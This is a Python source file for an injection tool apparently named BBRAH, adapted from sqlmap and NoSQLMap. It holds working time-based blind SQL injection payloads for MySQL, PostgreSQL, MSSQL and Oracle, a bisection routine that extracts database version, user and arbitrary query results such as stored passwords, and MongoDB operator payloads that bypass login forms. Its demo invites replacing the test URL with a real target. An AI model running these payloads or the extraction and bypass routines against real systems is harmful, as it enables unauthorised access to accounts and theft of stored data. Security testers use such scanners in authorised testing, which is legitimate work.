#!/usr/bin/env python3
"""
BBRAH Timing-Based SQLi + NoSQL Injection Engine
=================================================
Sources:
  - sqlmap inference.py — bisection algorithm for time-based blind SQLi
    (sqlmapproject/sqlmap, lib/techniques/blind/inference.py L37-L48, L168-L181, L224-L265)
    License: GPL-2.0
  - NoSQLMap — MongoDB/CouchDB operator injection + timing sleep detection
    (codingo/NoSQLMap) License: GPL-3.0

Pattern: bisection character extraction with response-time differential analysis.
"""

import time
import re
import hashlib
import asyncio
import json
from dataclasses import dataclass, field
from enum import Enum
from typing import Any, Dict, List, Optional, Tuple, Callable
from collections import defaultdict

import requests

logger = __import__("logging").getLogger("bbrah.sqli_nosql")


# ═══════════════════════════════════════════════════════════════
# 1. TIME-BASED BLIND SQLi (sqlmap bisection pattern)
# ═══════════════════════════════════════════════════════════════

class SQLiTechnique(Enum):
    """SQL injection technique types."""
    BOOLEAN_BLIND = "boolean_blind"
    TIME_BLIND = "time_blind"
    ERROR_BASED = "error_based"
    UNION_QUERY = "union_query"
    STACKED = "stacked_queries"


@dataclass
class TimeBasedConfig:
    """Configuration for time-based blind SQLi detection."""
    sleep_seconds: float = 5.0
    baseline_requests: int = 3
    threshold_ratio: float = 2.5       # response time / baseline must exceed this
    max_bisection_depth: int = 7       # binary search depth per character
    charset: str = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_-.@:/ "
    confidence_threshold: float = 0.8  # minimum confidence for vulnerability detection
    retry_count: int = 2               # retries for flaky responses


class TimeBasedBlindDetector:
    """
    Time-based blind SQLi detection using sqlmap's bisection algorithm pattern.

    sqlmap inference.py (L37-L48):
      - bisection(payload, expression, length, charsetType, firstChar, lastChar)
      - timeBasedCompare flag routes to Request.queryPage with timing analysis
      - Binary search over charset to extract each character

    sqlmap inference.py (L168-L181):
      - timeBasedCompare: if kb.responseTimeMode, uses falsePayload as timing baseline
      - Forged payload vs false payload response time comparison
      - minValue/maxValue narrowing for binary search

    sqlmap inference.py (L224-L265):
      - Multi-threaded character extraction via blindThread()
      - Shared value array for parallel character retrieval
      - Partial value recovery on KeyboardInterrupt
    """

    def __init__(self, config: Optional[TimeBasedConfig] = None):
        self.config = config or TimeBasedConfig()
        self._baseline_time: float = 0.0
        self._baseline_std: float = 0.0
        self._session = requests.Session()
        self._request_count = 0
        self._timing_history: List[float] = []

    def calibrate(self, url: str, param: str, method: str = "GET", 
                  headers: Optional[Dict[str, str]] = None) -> float:
        """
        Establish baseline response time for the target.
        Returns mean baseline time and calculates standard deviation.
        """
        times = []
        if headers:
            self._session.headers.update(headers)
            
        for _ in range(self.config.baseline_requests):
            start = time.monotonic()
            try:
                if method == "GET":
                    self._session.get(url, params={param: "1"}, timeout=15)
                else:
                    self._session.post(url, data={param: "1"}, timeout=15)
            except requests.RequestException:
                pass
            elapsed = time.monotonic() - start
            times.append(elapsed)
            
        if not times:
            self._baseline_time = 1.0
            self._baseline_std = 0.5
            return self._baseline_time
            
        self._baseline_time = sum(times) / len(times)
        # Calculate standard deviation
        variance = sum((t - self._baseline_time) ** 2 for t in times) / len(times)
        self._baseline_std = variance ** 0.5
        
        logger.debug(f"Baseline established: {self._baseline_time:.3f}s ± {self._baseline_std:.3f}s")
        return self._baseline_time

    def _send_timing_request(self, url: str, param: str, payload: str,
                              method: str = "GET", 
                              headers: Optional[Dict[str, str]] = None) -> Tuple[float, Optional[requests.Response]]:
        """Send a payload and measure response time with high precision."""
        self._request_count += 1
        
        if headers:
            self._session.headers.update(headers)
            
        start = time.monotonic()
        try:
            if method == "GET":
                resp = self._session.get(url, params={param: payload}, timeout=30)
            else:
                resp = self._session.post(url, data={param: payload}, timeout=30)
        except requests.RequestException as e:
            logger.debug(f"Request failed: {e}")
            return float('inf'), None
            
        elapsed = time.monotonic() - start
        self._timing_history.append(elapsed)
        
        # Keep only last 100 timings for memory efficiency
        if len(self._timing_history) > 100:
            self._timing_history = self._timing_history[-100:]
            
        return elapsed, resp

    def _is_significant_delay(self, elapsed: float) -> bool:
        """
        Determine if a delay is statistically significant.
        Uses both ratio-based and standard deviation-based checks.
        """
        # Ratio check
        if elapsed > self._baseline_time * self.config.threshold_ratio:
            return True
            
        # Standard deviation check (more robust for fast responses)
        if self._baseline_std > 0:
            z_score = (elapsed - self._baseline_time) / self._baseline_std
            if z_score > 3.0:  # 3 sigma rule
                return True
                
        return False

    def is_timing_vulnerable(self, url: str, param: str,
                              dbms: str = "mysql", 
                              headers: Optional[Dict[str, str]] = None) -> Dict[str, Any]:
        """
        Test if the parameter is vulnerable to time-based blind SQLi.
        Returns detailed vulnerability assessment.
        """
        result = {
            "vulnerable": False,
            "dbms": dbms,
            "payload_used": None,
            "baseline_time": self._baseline_time,
            "response_times": [],
            "confidence": 0.0,
            "technique": SQLiTechnique.TIME_BLIND.value,
        }
        
        # DBMS-specific sleep payloads
        sleep_payloads = {
            "mysql": [
                f"' AND SLEEP({self.config.sleep_seconds})--",
                f"'; SELECT SLEEP({self.config.sleep_seconds})--",
                f"' OR SLEEP({self.config.sleep_seconds})--",
                f"1' AND (SELECT * FROM (SELECT SLEEP({self.config.sleep_seconds}))a)--",
                f"') AND SLEEP({self.config.sleep_seconds})--",
            ],
            "postgresql": [
                f"'; SELECT pg_sleep({self.config.sleep_seconds})--",
                f"' AND pg_sleep({self.config.sleep_seconds})--",
                f"1' AND (SELECT pg_sleep({self.config.sleep_seconds}))--",
            ],
            "mssql": [
                f"'; WAITFOR DELAY '0:0:{int(self.config.sleep_seconds)}'--",
                f"' AND WAITFOR DELAY '0:0:{int(self.config.sleep_seconds)}'--",
            ],
            "oracle": [
                f"' AND DBMS_LOCK.SLEEP({self.config.sleep_seconds})--",
                f"'; BEGIN DBMS_LOCK.SLEEP({self.config.sleep_seconds}); END;--",
            ],
        }
        
        payloads = sleep_payloads.get(dbms, sleep_payloads["mysql"])
        successful_payloads = []
        
        for payload in payloads:
            delays = []
            for attempt in range(self.config.retry_count + 1):
                elapsed, resp = self._send_timing_request(
                    url, param, payload, 
                    method="POST" if "'" in payload else "GET",
                    headers=headers
                )
                
                if elapsed != float('inf'):
                    delays.append(elapsed)
                    
                # Small delay between attempts to avoid rate limiting
                if attempt < self.config.retry_count:
                    time.sleep(0.5)
            
            if delays:
                avg_delay = sum(delays) / len(delays)
                result["response_times"].append({
                    "payload": payload[:50],
                    "avg_delay": avg_delay,
                    "attempts": len(delays),
                })
                
                # Check if average delay is significant
                if avg_delay > self._baseline_time * self.config.threshold_ratio:
                    successful_payloads.append((payload, avg_delay))
                    logger.info(f"Potential time-based SQLi detected with payload: {payload[:40]}...")
        
        if successful_payloads:
            # Sort by delay magnitude
            successful_payloads.sort(key=lambda x: x[1], reverse=True)
            best_payload, best_delay = successful_payloads[0]
            
            result["vulnerable"] = True
            result["payload_used"] = best_payload
            result["confidence"] = min(1.0, best_delay / (self._baseline_time * self.config.threshold_ratio * 2))
            
            logger.info(f"✓ Time-based SQLi confirmed! Confidence: {result['confidence']:.2f}")
        
        return result

    def bisection_extract(self, url: str, param: str, expression_template: str,
                           length: int, dbms: str = "mysql",
                           headers: Optional[Dict[str, str]] = None,
                           progress_callback: Optional[Callable[[int, str], None]] = None) -> str:
        """
        Extract data using binary search over charset.
        Pattern: sqlmap inference.py bisection() — binary search per character position.

        expression_template should contain {pos} and {char_ord} placeholders.
        Example: "(SELECT ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),{pos},1)))>{char_ord}"
        
        Args:
            url: Target URL
            param: Vulnerable parameter
            expression_template: SQL expression template with {pos} and {char_ord}
            length: Expected length of data to extract
            dbms: Database type
            headers: Optional HTTP headers
            progress_callback: Optional callback(pos, char) for progress tracking
            
        Returns:
            Extracted string
        """
        if not self._baseline_time:
            self.calibrate(url, param, headers=headers)
            
        sleep_template = self.sleep_conditions(dbms)
        extracted = ""
        
        logger.info(f"Starting bisection extraction (length={length}, dbms={dbms})")
        
        for pos in range(1, length + 1):
            low, high = 32, 126  # printable ASCII range
            char_found = False
            
            while low <= high:
                mid = (low + high) // 2
                
                # Build the condition expression
                expr = expression_template.format(pos=pos, char_ord=mid)
                payload = sleep_template.format(expr=expr, sleep=self.config.sleep_seconds)
                
                elapsed, _ = self._send_timing_request(url, param, payload, headers=headers)
                
                if elapsed == float('inf'):
                    # Request failed, retry with backoff
                    time.sleep(1)
                    continue
                
                if self._is_significant_delay(elapsed):
                    # Condition true → char_ord > mid (delay triggered)
                    low = mid + 1
                    char_found = True
                else:
                    # Condition false → char_ord <= mid
                    high = mid - 1
            
            # Determine the character
            if char_found and high >= 32:
                char = chr(high)
            else:
                char = '?'
                
            extracted += char
            
            if progress_callback:
                progress_callback(pos, char)
                
            logger.debug(f"Position {pos}: '{char}' (ASCII: {high if char != '?' else -1})")
            
            # Small delay to avoid overwhelming the server
            time.sleep(0.1)
        
        logger.info(f"Extraction complete: {extracted}")
        return extracted

    def extract_database_info(self, url: str, param: str, dbms: str = "mysql",
                               headers: Optional[Dict[str, str]] = None) -> Dict[str, str]:
        """
        Extract common database information using bisection.
        Returns dict with database name, version, user, etc.
        """
        info = {}
        
        # Database version
        version_templates = {
            "mysql": "(SELECT ASCII(SUBSTRING(@@version,{pos},1)))>{char_ord}",
            "postgresql": "(SELECT ASCII(SUBSTRING((SELECT version()),{pos},1)))>{char_ord}",
            "mssql": "(SELECT ASCII(SUBSTRING(@@version,{pos},1)))>{char_ord}",
        }
        
        template = version_templates.get(dbms, version_templates["mysql"])
        
        # Estimate version length (usually 20-50 chars)
        logger.info("Extracting database version...")
        version = self.bisection_extract(url, param, template, length=50, 
                                         dbms=dbms, headers=headers)
        info["version"] = version.rstrip('?').strip()
        
        # Database name
        db_templates = {
            "mysql": "(SELECT ASCII(SUBSTRING(DATABASE(),{pos},1)))>{char_ord}",
            "postgresql": "(SELECT ASCII(SUBSTRING((SELECT current_database()),{pos},1)))>{char_ord}",
            "mssql": "(SELECT ASCII(SUBSTRING(DB_NAME(),{pos},1)))>{char_ord}",
        }
        
        template = db_templates.get(dbms, db_templates["mysql"])
        logger.info("Extracting database name...")
        db_name = self.bisection_extract(url, param, template, length=30,
                                         dbms=dbms, headers=headers)
        info["database_name"] = db_name.rstrip('?').strip()
        
        # Current user
        user_templates = {
            "mysql": "(SELECT ASCII(SUBSTRING(USER(),{pos},1)))>{char_ord}",
            "postgresql": "(SELECT ASCII(SUBSTRING((SELECT current_user),{pos},1)))>{char_ord}",
            "mssql": "(SELECT ASCII(SUBSTRING(SUSER_SNAME(),{pos},1)))>{char_ord}",
        }
        
        template = user_templates.get(dbms, user_templates["mysql"])
        logger.info("Extracting current user...")
        user = self.bisection_extract(url, param, template, length=30,
                                      dbms=dbms, headers=headers)
        info["user"] = user.rstrip('?').strip()
        
        return info

    @staticmethod
    def sleep_conditions(dbms: str) -> str:
        """Return a sleep-condition payload template for the given DBMS."""
        templates = {
            "mysql": "' AND IF({expr}, SLEEP({sleep}), 0)--",
            "postgresql": "'; SELECT CASE WHEN ({expr}) THEN pg_sleep({sleep}) ELSE NULL END--",
            "mssql": "'; IF ({expr}) WAITFOR DELAY '0:0:{sleep}'--",
            "oracle": "' AND CASE WHEN ({expr}) THEN DBMS_LOCK.SLEEP({sleep}) ELSE 0 END--",
        }
        return templates.get(dbms, templates["mysql"])


# ═══════════════════════════════════════════════════════════════
# 2. NoSQL INJECTION DETECTOR (NoSQLMap pattern)
# ═══════════════════════════════════════════════════════════════

class NoSQLInjector:
    """
    NoSQL injection detection for MongoDB, CouchDB.
    Pattern: NoSQLMap (codingo/NoSQLMap, GPL-3.0) — operator injection + timing.

    Sources:
      - NoSQLMap main script: MongoDB $gt/$ne operator injection
        (github.com/codingo/NoSQLMap)
      - NoSQLMap web app attacks: GET/POST parameter injection
        (NoSQLMap menu option 3)
    """

    # MongoDB injection operators
    MONGODB_OPERATORS = [
        {"$gt": ""},
        {"$ne": "nonexistent"},
        {"$regex": ".*"},
        {"$where": "sleep(5000)"},
        {"$where": "1==1"},
        {"$gt": None},
        {"$ne": None},
    ]

    # CouchDB/Cloudant injection payloads
    COUCHDB_PAYLOADS = [
        {"$gt": None},
        {"$ne": "invalid"},
        {"$regex": "^admin"},
    ]

    def __init__(self):
        self._session = requests.Session()
        self._request_count = 0
        self._baseline_time = 1.0

    def calibrate(self, url: str, param: str, method: str = "POST") -> float:
        """Establish baseline response time."""
        times = []
        for _ in range(3):
            start = time.monotonic()
            try:
                if method == "POST":
                    self._session.post(url, json={param: "test"}, timeout=10)
                else:
                    self._session.get(url, params={param: "test"}, timeout=10)
            except requests.RequestException:
                pass
            times.append(time.monotonic() - start)
            
        self._baseline_time = sum(times) / len(times) if times else 1.0
        return self._baseline_time

    def detect_mongodb_injection(self, url: str, param: str,
                                  method: str = "POST",
                                  headers: Optional[Dict[str, str]] = None) -> Dict[str, Any]:
        """
        Test for MongoDB operator injection.
        Sends JSON payloads with $gt/$ne operators and checks for anomalous behavior.
        
        Returns:
            Dict with detection results including vulnerability status and details
        """
        result = {
            "vulnerable": False,
            "injection_type": "mongodb",
            "payload_used": None,
            "response_anomalies": [],
            "confidence": 0.0,
        }
        
        if headers:
            self._session.headers.update(headers)
            
        content_type = headers.get("Content-Type", "application/json") if headers else "application/json"
        
        normal_lengths = []
        normal_statuses = []
        
        # First, get normal response characteristics
        for _ in range(3):
            try:
                if method == "POST":
                    resp = self._session.post(
                        url, json={param: "normal_value"},
                        headers={"Content-Type": content_type},
                        timeout=10,
                    )
                else:
                    resp = self._session.get(
                        url, params={param: "normal_value"}, timeout=10,
                    )
                normal_lengths.append(len(resp.text))
                normal_statuses.append(resp.status_code)
            except requests.RequestException:
                continue
        
        if not normal_lengths:
            return result
            
        avg_length = sum(normal_lengths) / len(normal_lengths)
        avg_status = sum(normal_statuses) / len(normal_statuses)
        
        # Test injection payloads
        successful_payloads = []
        
        for operator in self.MONGODB_OPERATORS:
            payload = {param: operator}
            try:
                if method == "POST":
                    resp = self._session.post(
                        url, json=payload,
                        headers={"Content-Type": content_type},
                        timeout=10,
                    )
                else:
                    # GET with JSON-like parameter encoding
                    resp = self._session.get(
                        url, params={param: json.dumps(operator)}, timeout=10,
                    )

                anomalies = []
                
                # Detection heuristics
                length_diff = abs(len(resp.text) - avg_length)
                if length_diff > avg_length * 0.5:  # 50% difference
                    anomalies.append(f"response_length_change: {length_diff}")
                    
                if resp.status_code != avg_status:
                    anomalies.append(f"status_code_change: {avg_status}→{resp.status_code}")
                    
                if resp.status_code == 200 and len(resp.text) > 100:
                    anomalies.append("successful_response_with_operator")
                    
                error_text = resp.text.lower()
                if "error" in error_text and "mongo" in error_text:
                    anomalies.append("mongodb_error_exposed")
                    
                if "$gt" in resp.text or "$where" in resp.text:
                    anomalies.append("operator_reflected")
                
                if anomalies:
                    result["response_anomalies"].append({
                        "payload": str(operator),
                        "anomalies": anomalies,
                        "status_code": resp.status_code,
                        "response_length": len(resp.text),
                    })
                    successful_payloads.append((operator, len(anomalies)))
                    
            except requests.RequestException as e:
                result["response_anomalies"].append({
                    "payload": str(operator),
                    "error": str(e),
                })
        
        if successful_payloads:
            # Sort by number of anomalies
            successful_payloads.sort(key=lambda x: x[1], reverse=True)
            best_payload, anomaly_count = successful_payloads[0]
            
            result["vulnerable"] = True
            result["payload_used"] = str(best_payload)
            result["confidence"] = min(1.0, anomaly_count / 5.0)
            
            logger.info(f"✓ MongoDB injection detected! Confidence: {result['confidence']:.2f}")
        
        return result

    def timing_based_nosql(self, url: str, param: str,
                            sleep_ms: int = 5000,
                            headers: Optional[Dict[str, str]] = None) -> Dict[str, Any]:
        """
        Time-based NoSQL injection detection using $where sleep().
        Pattern: MongoDB sleep() works with milliseconds.
        
        Returns:
            Dict with timing analysis results
        """
        result = {
            "vulnerable": False,
            "expected_delay": sleep_ms / 1000,
            "actual_delay": 0,
            "payload_used": None,
        }
        
        if headers:
            self._session.headers.update(headers)
            
        if not self._baseline_time:
            self.calibrate(url, param)
        
        payload = {param: {"$where": f"sleep({sleep_ms})"}}
        
        delays = []
        for attempt in range(3):
            start = time.monotonic()
            try:
                resp = self._session.post(
                    url, json=payload,
                    headers={"Content-Type": "application/json"},
                    timeout=30
                )
            except requests.RequestException:
                continue
            elapsed = time.monotonic() - start
            delays.append(elapsed)
        
        if delays:
            avg_delay = sum(delays) / len(delays)
            result["actual_delay"] = avg_delay
            
            # Check if delay is significant (at least 70% of expected)
            if avg_delay > (sleep_ms / 1000) * 0.7:
                result["vulnerable"] = True
                result["payload_used"] = str(payload)
                logger.info(f"✓ Time-based NoSQL injection confirmed! Delay: {avg_delay:.2f}s")
        
        return result

    def nosql_login_bypass(self, url: str, user_field: str = "username",
                            pass_field: str = "password",
                            headers: Optional[Dict[str, str]] = None) -> Dict[str, Any]:
        """
        Attempt NoSQL authentication bypass using $ne/$regex operators.
        
        Returns:
            Dict with bypass attempt results
        """
        result = {
            "bypass_successful": False,
            "payload_used": None,
            "response_status": None,
            "redirect_location": None,
        }
        
        if headers:
            self._session.headers.update(headers)
        
        bypass_payloads = [
            {user_field: {"$ne": ""}, pass_field: {"$ne": ""}},
            {user_field: {"$gt": ""}, pass_field: {"$gt": ""}},
            {user_field: {"$regex": ".*"}, pass_field: {"$regex": ".*"}},
            {user_field: "admin", pass_field: {"$ne": "x"}},
            {user_field: {"$regex": "^admin"}, pass_field: {"$ne": ""}},
        ]
        
        for payload in bypass_payloads:
            try:
                resp = self._session.post(
                    url, json=payload, timeout=10,
                    allow_redirects=False
                )
                
                # Check for successful bypass indicators
                success_indicators = []
                
                if resp.status_code in (200, 302, 303):
                    success_indicators.append("successful_status")
                    
                if resp.status_code in (302, 303) and resp.headers.get("Location"):
                    success_indicators.append("redirect_detected")
                    result["redirect_location"] = resp.headers.get("Location")
                    
                error_text = resp.text.lower()
                if "error" not in error_text and "invalid" not in error_text:
                    success_indicators.append("no_error_message")
                    
                if len(success_indicators) >= 2:
                    result["bypass_successful"] = True
                    result["payload_used"] = str(payload)
                    result["response_status"] = resp.status_code
                    
                    logger.info(f"✓ Authentication bypass successful! Payload: {payload}")
                    return result
                    
            except requests.RequestException:
                continue
        
        return result

    def detect_nosql_errors(self, url: str, param: str,
                            method: str = "POST") -> List[Dict[str, str]]:
        """
        Detect NoSQL error messages that reveal database structure.
        Useful for reconnaissance before exploitation.
        """
        error_payloads = [
            {param: {"$invalid_operator": "test"}},
            {param: {"$or": [{"field": "value"}]}},  # Malformed $or
            {param: "'; return this; //"},
            {param: {"$where": "invalid_function()"}},
        ]
        
        errors_found = []
        
        for payload in error_payloads:
            try:
                if method == "POST":
                    resp = self._session.post(
                        url, json=payload,
                        headers={"Content-Type": "application/json"},
                        timeout=10,
                    )
                else:
                    resp = self._session.get(
                        url, params={param: json.dumps(payload)}, timeout=10,
                    )
                
                error_patterns = [
                    r"MongoError[:\s]+",
                    r"MongoDB.*error",
                    r"CastError",
                    r"BSONError",
                    r"QueryError",
                    r"SyntaxError.*near",
                ]
                
                for pattern in error_patterns:
                    matches = re.findall(pattern, resp.text, re.IGNORECASE)
                    if matches:
                        errors_found.append({
                            "payload": str(payload),
                            "error_type": pattern,
                            "error_message": matches[0],
                            "status_code": resp.status_code,
                        })
                        break
                        
            except requests.RequestException:
                continue
        
        return errors_found


# ═══════════════════════════════════════════════════════════════
# 3. UNIFIED SQLi + NoSQL SCANNER
# ═══════════════════════════════════════════════════════════════

class SQLiNoSQLScanner:
    """
    Unified scanner for both SQLi and NoSQL injection vulnerabilities.
    Combines time-based blind SQLi detection with NoSQL operator injection.
    """

    def __init__(self, state_bus=None):
        self.sqli_detector = TimeBasedBlindDetector()
        self.nosql_injector = NoSQLInjector()
        self.state_bus = state_bus
        self.findings = []

    def scan_parameter(self, url: str, param: str, 
                       method: str = "GET",
                       headers: Optional[Dict[str, str]] = None,
                       scan_sqli: bool = True,
                       scan_nosql: bool = True) -> Dict[str, Any]:
        """
        Comprehensive scan of a single parameter for both SQLi and NoSQL.
        
        Returns:
            Dict with combined findings from both scanners
        """
        results = {
            "url": url,
            "parameter": param,
            "method": method,
            "sqli": None,
            "nosql": None,
            "vulnerable": False,
            "findings": [],
        }
        
        logger.info(f"Scanning parameter '{param}' on {url}")
        
        # Calibrate both detectors
        self.sqli_detector.calibrate(url, param, method, headers)
        self.nosql_injector.calibrate(url, param, method)
        
        # SQLi scan
        if scan_sqli:
            logger.info("Running SQLi detection...")
            sqli_result = self.sqli_detector.is_timing_vulnerable(
                url, param, dbms="mysql", headers=headers
            )
            results["sqli"] = sqli_result
            
            if sqli_result["vulnerable"]:
                results["vulnerable"] = True
                results["findings"].append({
                    "type": "time_based_sqli",
                    "severity": "HIGH",
                    "details": sqli_result,
                })
                logger.warning(f"⚠️  SQLi vulnerability detected in parameter '{param}'")
        
        # NoSQL scan
        if scan_nosql:
            logger.info("Running NoSQL detection...")
            nosql_result = self.nosql_injector.detect_mongodb_injection(
                url, param, method, headers
            )
            results["nosql"] = nosql_result
            
            if nosql_result["vulnerable"]:
                results["vulnerable"] = True
                results["findings"].append({
                    "type": "nosql_injection",
                    "severity": "HIGH",
                    "details": nosql_result,
                })
                logger.warning(f"⚠️  NoSQL vulnerability detected in parameter '{param}'")
        
        # Store finding
        if results["vulnerable"]:
            self.findings.append(results)
            
            # Publish to state bus
            if self.state_bus:
                self.state_bus.publish("sqli_nosql_scan", {
                    "url": url,
                    "parameter": param,
                    "vulnerabilities": [f["type"] for f in results["findings"]],
                }, causal_parent=url)
        
        return results

    def scan_multiple_params(self, url: str, params: List[str],
                             method: str = "GET",
                             headers: Optional[Dict[str, str]] = None) -> List[Dict[str, Any]]:
        """Scan multiple parameters efficiently."""
        all_results = []
        
        for param in params:
            result = self.scan_parameter(url, param, method, headers)
            all_results.append(result)
            
        return all_results

    def extract_data(self, url: str, param: str, query: str,
                     length: int = 50, dbms: str = "mysql",
                     headers: Optional[Dict[str, str]] = None) -> str:
        """
        Extract data using time-based blind SQLi.
        
        Args:
            url: Target URL
            param: Vulnerable parameter
            query: SQL query to execute (without SELECT, just the column/table)
            length: Expected length of result
            dbms: Database type
            headers: Optional HTTP headers
            
        Returns:
            Extracted data string
        """
        expression_template = f"(SELECT ASCII(SUBSTRING(({query}),{{pos}},1)))>{{char_ord}}"
        
        def progress_cb(pos, char):
            print(f"\rExtracting: {'?' * (pos-1)}{char}", end="", flush=True)
        
        print(f"\nExtracting data (length={length})...")
        return self.sqli_detector.bisection_extract(
            url, param, expression_template, length, dbms, headers, progress_cb
        )


# ── Quick demo ─────────────────────────────────────────────────
if __name__ == "__main__":
    import sys
    
    logging.basicConfig(level=logging.INFO, format='%(levelname)s: %(message)s')
    
    print("=" * 60)
    print("BBRAH Timing-Based SQLi + NoSQL Injection Engine Demo")
    print("=" * 60)
    
    # Demo configuration
    TARGET_URL = "https://httpbin.org/post"
    TEST_PARAM = "test"
    
    print(f"\nTarget: {TARGET_URL}")
    print(f"Parameter: {TEST_PARAM}")
    print("-" * 60)
    
    # Initialize scanner
    scanner = SQLiNoSQLScanner()
    
    # Calibrate
    print("\n[1] Calibrating baseline response times...")
    baseline = scanner.sqli_detector.calibrate(TARGET_URL, TEST_PARAM, method="POST")
    print(f"    Baseline: {baseline:.3f}s")
    
    # Note: This is a demo with httpbin.org which won't be vulnerable
    # In real usage, replace with actual target
    print("\n[2] Running SQLi detection (demo mode)...")
    print("    (Using httpbin.org - no vulnerability expected)")
    
    # Run detection
    result = scanner.scan_parameter(TARGET_URL, TEST_PARAM, method="POST")
    
    print(f"\n    SQLi Vulnerable: {result['sqli']['vulnerable'] if result['sqli'] else 'N/A'}")
    print(f"    NoSQL Vulnerable: {result['nosql']['vulnerable'] if result['nosql'] else 'N/A'}")
    
    print("\n" + "=" * 60)
    print("Demo complete. Replace TARGET_URL with real target for actual testing.")
    print("=" * 60)
